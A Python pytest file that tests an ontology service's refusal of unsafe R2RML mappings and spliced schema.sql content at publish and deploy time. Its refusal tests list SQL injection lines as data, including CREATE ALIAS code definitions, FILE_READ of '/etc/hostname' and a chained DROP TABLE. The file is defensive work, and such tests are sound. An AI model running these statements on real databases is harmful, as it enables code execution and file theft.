    def test_a_proposal_that_redefines_the_map_as_a_table_keeps_the_joins_into_it(
        self, versions_aws: object, schema_sql: MagicMock, caplog: pytest.LogCaptureFixture
    ) -> None:
        from coa_ontology.versions import publish, snapshot

        with _published_before_the_fix():
            publish.publish_version(_publish_request(_r2rml(_CUSTOMERS_JOINING_THE_VIEW, _BAD)))  # type: ignore[arg-type]

        with caplog.at_level(logging.ERROR, logger="versions.publish"):
            assert publish.publish_version(_publish_request(_r2rml(_ROWS), "p-2")) == 2  # type: ignore[arg-type]

        body = _version_mapping(2)
        assert set(_table_names(body)) == {'"public"."customers"', "rows"}
        joins = set(snapshot.parse_turtle(body).objects(None, snapshot.RR.parentTriplesMap))
        assert {str(j) for j in joins} == {f"{_EX}RowMap"}
        assert "dropped" not in caplog.text

    def test_the_designer_and_the_bridge_build_on_the_mapping_without_it(
        self, versions_aws: object, schema_sql: MagicMock
    ) -> None:
        """A draft is opened and rebased on ``union_candidate``; the document bridge plans on ``publish_base``."""
        from coa_ontology.versions import publish, snapshot

        with _published_before_the_fix():
            publish.publish_version(_publish_request(_r2rml(_CUSTOMERS_JOINING_THE_VIEW, _BAD)))  # type: ignore[arg-type]

        _, r2rml = publish.union_candidate(_publish_request(_r2rml(_ORDERS), "p-2"), 1)  # type: ignore[arg-type]
        assert {str(t) for t in r2rml.objects(None, snapshot.RR.tableName)} == {'"public"."customers"', "orders"}
        assert not set(r2rml.objects(None, snapshot.RR.parentTriplesMap))

        base = publish.publish_base(_NS, _ONTO)
        assert base is not None
        assert set(_table_names(base[1])) == {'"public"."customers"'}

    def test_a_first_version_captured_from_latest_keeps_it_and_the_next_drops_it(
        self, versions_aws: object, schema_sql: MagicMock
    ) -> None:
        """v1 takes ``latest/schema.sql`` as it is, so its mapping keeps the name a deployment refuses."""
        from coa_ontology import dynamo_store
        from coa_ontology.versions import deploy, publish, storage

        dynamo_store.put_ontology_registry(_NS, _ONTO, {"uri": _ONTO, "ontology_type": "induced"})
        for name, body in (("mappings.r2rml", _r2rml(_CUSTOMERS, _BAD)), ("schema.sql", _SPLICED_SCHEMA_SQL)):
            versions_aws.s3.put_object(  # type: ignore[attr-defined]
                Bucket=versions_aws.bucket,  # type: ignore[attr-defined]
                Key=storage.latest_key(_NS, name),
                Body=body.encode(),
            )
        with patch("coa_ontology.stores.neptune_db_graph._gsp_get_turtle", return_value=_ONTOLOGY):
            assert publish.publish_version(_publish_request(_r2rml(_ORDERS), "p-2")) == 2  # type: ignore[arg-type]

        assert set(_table_names(_version_mapping(1))) == {'"public"."customers"', _BAD_NAME}
        assert storage.read_version_file(_NS, 1, "vkg/schema.sql") == _SPLICED_SCHEMA_SQL
        assert "rr:tableName must be a SQL identifier path" in (deploy._load_target(_NS, 1).mapping_refusal or "")
        assert set(_table_names(_version_mapping(2))) == {'"public"."customers"', "orders"}
        assert deploy._load_target(_NS, 2).mapping_refusal is None


class TestDeployRefusesAStoredView:
    """A deploy, a rollback and a redeploy included, copies a version's files to
    ``latest/`` as they are. A version published before publishing refused them is
    therefore refused when its mapping holds an ``rr:sqlQuery`` view or a
    non-identifier ``rr:tableName`` (from which the generator of the time may have
    spliced SQL into its ``vkg/schema.sql``), before anything is written.
    """

    @pytest.mark.parametrize(
        "mapping", [_r2rml(_CUSTOMERS, _VIEW), _r2rml(_CUSTOMERS, _BAD)], ids=["view", "non-identifier-table-name"]
    )
    def test_is_refused_before_anything_is_written(self, versions_aws: object, mapping: str) -> None:
        from coa_ontology.versions import deploy, publish, registry

        with (
            _published_before_the_fix(),
            patch("coa_ontology.proposals._generate_schema_sql", return_value=_SCHEMA_SQL),
        ):
            assert publish.publish_version(_publish_request(mapping)) == 1  # type: ignore[arg-type]

        with pytest.raises(deploy.DeployConflictError, match="version 1 cannot be served: Invalid R2RML"):
            deploy.start_deployment(_NS, 1, requested_by="bob")

        assert registry.deploy_lock_holder(_NS) is None
        assert registry.list_deployments(_NS) == []
        assert registry.get_active(_NS) is None
        assert _s3_keys(versions_aws, f"ontologies/{_NS}/latest/") == []

    def test_a_mapping_that_does_not_parse_is_refused(self, versions_aws: object) -> None:
        from coa_ontology.versions import deploy, publish, storage

        with patch("coa_ontology.proposals._generate_schema_sql", return_value=_SCHEMA_SQL):
            publish.publish_version(_publish_request(_r2rml(_CUSTOMERS)))  # type: ignore[arg-type]
        versions_aws.s3.put_object(  # type: ignore[attr-defined]
            Bucket=versions_aws.bucket,  # type: ignore[attr-defined]
            Key=storage.version_key(_NS, 1, "mappings.r2rml"),
            Body=b"not turtle <<<",
        )

        with pytest.raises(deploy.DeployConflictError, match="version 1 cannot be served: its mapping does not parse"):
            deploy.start_deployment(_NS, 1, requested_by="bob")

    def test_a_version_published_after_the_fix_is_not_refused(self, versions_aws: object) -> None:
        from coa_ontology.versions import deploy, publish

        with patch("coa_ontology.proposals._generate_schema_sql", return_value=_SCHEMA_SQL):
            publish.publish_version(_publish_request(_r2rml(_CUSTOMERS, _ORDERS)))  # type: ignore[arg-type]

        assert deploy._load_target(_NS, 1).mapping_refusal is None
        assert deploy._schema_refusal(_NS, 1) is None

    def test_a_first_version_with_spliced_schema_sql_beside_a_clean_mapping_is_refused(
        self, versions_aws: object
    ) -> None:
        """v1 copies ``latest/schema.sql`` as it is. A later pre-version accept could drop the bad map
        from ``latest/`` but fail to regenerate ``schema.sql``, so no name in the mapping is refused."""
        from coa_ontology import dynamo_store
        from coa_ontology.versions import deploy, publish, registry, storage

        dynamo_store.put_ontology_registry(_NS, _ONTO, {"uri": _ONTO, "ontology_type": "induced"})
        for name, body in (("mappings.r2rml", _r2rml(_CUSTOMERS)), ("schema.sql", _SPLICED_SCHEMA_SQL)):
            versions_aws.s3.put_object(  # type: ignore[attr-defined]
                Bucket=versions_aws.bucket,  # type: ignore[attr-defined]
                Key=storage.latest_key(_NS, name),
                Body=body.encode(),
            )
        with (
            patch("coa_ontology.stores.neptune_db_graph._gsp_get_turtle", return_value=_ONTOLOGY),
            patch("coa_ontology.proposals._generate_schema_sql", return_value=_SCHEMA_SQL),
        ):
            assert publish.publish_version(_publish_request(_r2rml(_ORDERS), "p-2")) == 2  # type: ignore[arg-type]
        assert storage.read_version_file(_NS, 1, "vkg/schema.sql") == _SPLICED_SCHEMA_SQL
        assert deploy._load_target(_NS, 1).mapping_refusal is None
        latest_before = _s3_keys(versions_aws, f"ontologies/{_NS}/latest/")

        with pytest.raises(deploy.DeployConflictError, match=r"version 1 cannot be served: its vkg/schema\.sql") as e:
            deploy.start_deployment(_NS, 1, requested_by="bob")

        assert "FILE_READ" not in str(e.value)
        assert registry.deploy_lock_holder(_NS) is None
        assert registry.list_deployments(_NS) == []
        assert registry.get_active(_NS)["version"] == 1  # type: ignore[index]
        assert _s3_keys(versions_aws, f"ontologies/{_NS}/latest/") == latest_before
        # The version published onto it generated its own schema.sql, which may be served.
        assert deploy._schema_refusal(_NS, 2) is None


class TestDropSqlViews:
    """``snapshot.drop_sql_views``, which a publish applies to the mapping it inherits."""

    def test_drops_the_view_map_with_the_joins_into_it_and_keeps_the_rest(self) -> None:
        from coa_ontology.versions import snapshot

        r2rml = snapshot.parse_turtle(_r2rml(_CUSTOMERS_JOINING_THE_VIEW, _VIEW, _ORDERS))

        assert snapshot.drop_sql_views(r2rml) == [f"{_EX}RowMap"]
        # Exactly the mapping without the view's map and without the join into it.
        expected = snapshot.parse_turtle(_r2rml(_CUSTOMERS, _ORDERS))
        assert snapshot.canonical_nt(r2rml) == snapshot.canonical_nt(expected)
        snapshot.check_r2rml(snapshot.parse_turtle(_ONTOLOGY), r2rml)  # nothing is left dangling

    def test_a_predicate_object_map_keeps_the_object_maps_that_do_not_join_the_view(self) -> None:
        from coa_ontology.versions import snapshot

        def customers(*object_maps: str) -> str:
            pom = f" ;\n    rr:predicateObjectMap [ rr:predicate <{_EX}row> ; rr:objectMap {' , '.join(object_maps)} ]"
            return _tmap("Customer", r'rr:tableName "\"public\".\"customers\""', pom)

        to_orders, column = f"[ rr:parentTriplesMap <{_EX}OrderMap> ]", '[ rr:column "row_id" ]'
        r2rml = snapshot.parse_turtle(
            _r2rml(customers(f"[ rr:parentTriplesMap <{_EX}RowMap> ]", to_orders, column), _VIEW, _ORDERS)
        )

        assert snapshot.drop_sql_views(r2rml) == [f"{_EX}RowMap"]
        expected = snapshot.parse_turtle(_r2rml(customers(to_orders, column), _ORDERS))
        assert snapshot.canonical_nt(r2rml) == snapshot.canonical_nt(expected)
        snapshot.check_r2rml(snapshot.parse_turtle(_ONTOLOGY), r2rml)

    def test_a_mapping_without_a_view_is_left_as_it_is(self) -> None:
        from coa_ontology.versions import snapshot

        r2rml = snapshot.parse_turtle(_r2rml(_CUSTOMERS, _ORDERS))
        before = snapshot.canonical_nt(r2rml)

        assert snapshot.drop_sql_views(r2rml) == []
        assert snapshot.canonical_nt(r2rml) == before

    def test_a_view_no_map_reads_is_removed_too(self) -> None:
        from coa_ontology.versions import snapshot

        r2rml = snapshot.parse_turtle(_r2rml(_CUSTOMERS) + f'<{_EX}loose> rr:sqlQuery """{_ADMIN_QUERY}""" .\n')

        assert snapshot.drop_sql_views(r2rml) == []
        assert snapshot.canonical_nt(r2rml) == snapshot.canonical_nt(snapshot.parse_turtle(_r2rml(_CUSTOMERS)))


class TestDropUnemittableTableNames:
    """``snapshot.drop_unemittable_table_names``, which a publish applies to the parent version's mapping."""

    def test_drops_the_map_with_the_joins_into_it_and_keeps_the_rest(self) -> None:
        from coa_ontology.versions import snapshot

        r2rml = snapshot.parse_turtle(_r2rml(_CUSTOMERS_JOINING_THE_VIEW, _BAD, _ORDERS))

        assert snapshot.drop_unemittable_table_names(r2rml) == [f"{_EX}RowMap"]
        expected = snapshot.parse_turtle(_r2rml(_CUSTOMERS, _ORDERS))
        assert snapshot.canonical_nt(r2rml) == snapshot.canonical_nt(expected)
        snapshot.check_r2rml(snapshot.parse_turtle(_ONTOLOGY), r2rml)  # nothing is left dangling

    def test_identifier_paths_are_left_as_they_are(self) -> None:
        from coa_ontology.versions import snapshot

        r2rml = snapshot.parse_turtle(_r2rml(_CUSTOMERS, _ORDERS))
        before = snapshot.canonical_nt(r2rml)

        assert snapshot.drop_unemittable_table_names(r2rml) == []
        assert snapshot.canonical_nt(r2rml) == before

    def test_a_name_no_map_reads_is_removed_too(self) -> None:
        from coa_ontology.versions import snapshot

        r2rml = snapshot.parse_turtle(_r2rml(_CUSTOMERS) + f'<{_EX}loose> rr:tableName """{_BAD_NAME}""" .\n')

        assert snapshot.drop_unemittable_table_names(r2rml) == []
        assert snapshot.canonical_nt(r2rml) == snapshot.canonical_nt(snapshot.parse_turtle(_r2rml(_CUSTOMERS)))


class TestR2rmlRefusal:
    """``proposals.r2rml_refusal``: the edit boundary's rule for a parsed mapping, which publish and deploy apply."""

    def test_refuses_a_view_or_names_the_non_identifier_table_names(self) -> None:
        from coa_ontology.proposals import _R2RML_SQL_VIEW_REJECTION, r2rml_refusal
        from coa_ontology.versions import snapshot

        assert r2rml_refusal(snapshot.parse_turtle(_r2rml(_CUSTOMERS, _VIEW))) == _R2RML_SQL_VIEW_REJECTION
        refusal = r2rml_refusal(snapshot.parse_turtle(_r2rml(_CUSTOMERS, _BAD)))
        assert refusal is not None and "rr:tableName must be a SQL identifier path" in refusal
        assert _BAD_NAME in refusal and "customers" not in refusal

    def test_clears_a_mapping_of_identifier_paths(self) -> None:
        from coa_ontology.proposals import r2rml_refusal
        from coa_ontology.versions import snapshot

        assert r2rml_refusal(snapshot.parse_turtle(_r2rml(_CUSTOMERS, _ORDERS))) is None
        assert r2rml_refusal(snapshot.parse_turtle("")) is None


class TestSchemaSqlRefusal:
    """``proposals.schema_sql_refusal``: a deployment serves only the lines ``_tables_to_h2_ddl`` writes."""

    def test_clears_what_the_generator_writes(self) -> None:
        from coa_ontology.inducer.services.data_catalog import CatalogTable
        from coa_ontology.proposals import _CATALOG_TO_H2, _tables_to_h2_ddl, schema_sql_refusal

        types = [*_CATALOG_TO_H2, "GEOMETRY"]  # the last falls back to VARCHAR(255)
        wide = CatalogTable(
            id=f"{_DS}:wide",
            name='we"ird order lines',
            fullyQualifiedName='sales.we"ird order lines',
            datasourceId=_DS,
            sourceSchema="sales",
            columns=[{"name": f"c{i} {t}", "dataType": t} for i, t in enumerate(types)]
            + [{"name": "주문", "dataType": "INT"}],
            tableConstraints=[{"constraintType": "PRIMARY_KEY", "columns": ["c0 INT", "주문"]}],
        )
        shared = [_catalog_table("customers", schema="public"), _catalog_table("customers", schema="sales")]
        shared[1].id = f"{_DS}-b:customers"  # type: ignore[attr-defined]
        shared[1].datasourceId = f"{_DS}-b"  # type: ignore[attr-defined]
        empty = CatalogTable(id=f"{_DS}:empty", name="empty", fullyQualifiedName="db.empty", datasourceId=_DS)
        literals = ['"public"."customers"', '"sales"."customers"', "legacy.orders", '"q1.results"', "orders"]
        tables = [wide, *shared, empty, _catalog_table("orders"), _catalog_table("q1.results")]

        ddl = _tables_to_h2_ddl(tables, _table_names(_mapping(*literals)))

        assert "CREATE SCHEMA IF NOT EXISTS legacy;" in ddl  # the coverage guard's declaration
        assert "PRIMARY KEY" in ddl and "NOT NULL" in ddl and "()" in ddl
        assert schema_sql_refusal(ddl) is None
        assert schema_sql_refusal(_tables_to_h2_ddl(tables)) is None
        assert schema_sql_refusal(None) is None
        assert schema_sql_refusal("") is None

    @pytest.mark.parametrize("payload", _PAYLOADS)
    def test_refuses_a_name_an_unscreened_generator_spliced(self, payload: str) -> None:
        from coa_ontology.proposals import schema_sql_refusal

        ddl = "\n".join(
            [
                "-- Auto-generated schema for Ontop H2 validation (from datasource catalog)",
                'CREATE TABLE IF NOT EXISTS "orders" ("id" INTEGER);',
                f'CREATE TABLE IF NOT EXISTS {payload} ("id" INTEGER);',
            ]
        )

        refusal = schema_sql_refusal(ddl)

        assert refusal == "its vkg/schema.sql holds a statement the schema generator does not write (line 3)"

    @pytest.mark.parametrize(
        "line",
        [
            "CREATE ALIAS EXEC AS 'String e() { return null; }';",
            "CALL FILE_READ('/etc/hostname');",
            'CREATE TABLE IF NOT EXISTS "t" ("a" INTEGER); DROP TABLE "t";',
            'CREATE TABLE IF NOT EXISTS "t" ("a" INTEGER) AS SELECT 1;',
            'CREATE TABLE IF NOT EXISTS "t" ("a" INTEGER DEFAULT FILE_READ(\'/etc/hostname\'));',
            'CREATE SCHEMA IF NOT EXISTS "s" AUTHORIZATION sa;',
            "-- a comment\rCREATE ALIAS a AS 'x';",
            "/* a block comment */",
            'CREATE TABLE IF NOT EXISTS "t\tab" ("a" INTEGER);',
            'CREATE TABLE IF NOT EXISTS "unbalanced ("a" INTEGER);',
            " ",
        ],
    )
    def test_refuses_any_other_line(self, line: str) -> None:
        from coa_ontology.proposals import schema_sql_refusal

        assert schema_sql_refusal(f'CREATE SCHEMA IF NOT EXISTS "s";\n{line}') is not None
